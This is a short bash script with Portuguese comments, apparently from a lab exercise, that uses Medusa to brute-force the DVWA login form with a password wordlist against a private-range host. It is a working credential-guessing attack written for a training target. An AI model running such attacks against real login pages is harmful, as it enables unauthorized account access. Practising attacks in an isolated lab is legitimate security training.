#!/bin/bash
# Cenario 2 - Automacao de tentativas em formulario web (DVWA) com Medusa
# Uso: ./03-dvwa-bruteforce.sh <IP_DO_ALVO>
# Observacao: o DVWA exige sessao autenticada (PHPSESSID); ajuste conforme o nivel de seguranca.

ALVO="${1:-192.168.56.101}"

echo "[*] Iniciando tentativas no formulario do DVWA em $ALVO (laboratorio isolado)..."
medusa -h "$ALVO" -u admin -P wordlists/senhas.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m "FAIL=Username and/or password incorrect" \
  -t 4 -f
